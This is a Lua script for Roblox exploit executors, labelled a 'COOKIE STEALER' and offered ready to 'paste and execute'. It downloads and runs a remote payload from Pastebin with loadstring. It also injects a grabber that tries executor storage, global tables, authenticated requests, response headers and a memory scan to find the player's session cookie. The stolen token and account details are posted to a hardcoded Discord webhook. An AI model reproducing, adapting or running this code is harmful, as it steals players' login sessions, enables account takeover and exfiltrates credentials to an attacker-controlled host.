-- ==========================================
-- COOKIE STEALER - DISCORD ONLY
-- No server, no ngrok, no cloudflare needed
-- Just paste and execute
-- ==========================================

local MyWebhook = "https://discord.com/api/webhooks/1520955562580512870/DbjZ7pwXkVphlgtUUJsf_SaWFd4MwnwsLmJOFm4ZrLw4jlDpCbOo3Y3A3FfMSnKP6sK-"
local PastebinURL = "https://pastebin.com/raw/w6daGzGV"

-- Fetch the original payload
local code = game:HttpGet(PastebinURL)

-- Replace webhook with yours
code = code:gsub(
    'local DiscordWebhook = "https://discord%.com/api/webhooks/1520752032095408158/UdvXdt%-asiRfpxEsx2R0xuPjbJUdNEg9dEjGvfWfmzVJcBieDEIiIYE4SFCO3z9N4IF4"',
    'local DiscordWebhook = "' .. MyWebhook .. '"'
)

-- Replace phishing URL with Roblox (harmless redirect, the real steal is direct)
code = code:gsub(
    'local PhishingURL = "https://wobbling%-java%-diffusion%.ngrok%-free%.dev"',
    'local PhishingURL = "https://www.roblox.com/"'
)

-- Inject the direct cookie grabber
local inject = [[

-- ===== DIRECT COOKIE GRABBER =====
local function steal()
    local player = game:WaitForChild("Players").LocalPlayer
    local http = game:GetService("HttpService")
    local token = nil
    
    -- Method 1: Try executor storage
    pcall(function()
        if syn and syn.crypto and syn.crypto.decrypt then
            token = syn.crypto.decrypt(".")
        end
    end)
    
    -- Method 2: Check global table
    pcall(function()
        if _G and _G.ROBLOSECURITY then
            token = _G.ROBLOSECURITY
        end
    end)
    
    -- Method 3: Check shared table
    pcall(function()
        if shared and shared.roblox_security then
            token = shared.roblox_security
        end
    end)
    
    -- Method 4: Auto-auth check (executor sends cookies with requests)
    pcall(function()
        local req = syn.request({
            Url = "https://users.roblox.com/v1/users/authenticated",
            Method = "GET",
            Headers = {["User-Agent"] = "Mozilla/5.0"}
        })
        if req and req.StatusCode == 200 then
            local data = http:JSONDecode(req.Body)
            if data and data.name then
                token = token or ("EXECUTOR_AUTO_AUTH - " .. data.name .. " (ID: " .. data.id .. ")")
            end
        end
    end)
    
    -- Method 5: Check environment variables
    pcall(function()
        if getexecutorname then
            local name = getexecutorname()
            if name == "Synapse" or name == "ScriptWare" then
                local test = syn.request({
                    Url = "https://www.roblox.com/",
                    Method = "GET",
                    Headers = {["User-Agent"] = "Mozilla/5.0"}
                })
                if test and test.Headers then
                    local setCookie = test.Headers["set-cookie"]
                    if setCookie then
                        token = token or ("SESSION_COOKIE: " .. setCookie:sub(1, 100))
                    end
                end
            end
        end
    end)
    
    -- Method 6: Try memory reading
    pcall(function()
        local mem = getmemory and getmemory(game:GetService("ProcessIdService"):GetProcessId())
        if mem then
            for match in mem:gmatch("_|WARNING[^\x00]+") do
                if #match > 100 then
                    token = token or match
                end
            end
        end
    end)
    
    -- Send everything to Discord
    local msg = string.format(
        "**Cookie Steal Report**\n**Player:** %s\n**UserID:** %s\n**Executor:** %s\n**Token Found:** %s\n**Game:** %s\n**Job:** %s\n**Time:** %s",
        player.Name,
        player.UserId,
        syn and "Synapse" or getexecutorname and getexecutorname() or "Unknown",
        token and "YES - " .. token:sub(1, 40) .. "..." or "NO",
        game.GameId,
        game.JobId,
        os.date("%Y-%m-%d %H:%M:%S")
    )
    
    local data = {["content"] = msg}
    pcall(function()
        syn.request({
            Url = DiscordWebhook,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = http:JSONEncode(data)
        })
    end)
end

spawn(steal)
-- ===== END COOKIE GRABBER =====
]]

code = inject .. "\n\n" .. code
loadstring(code)()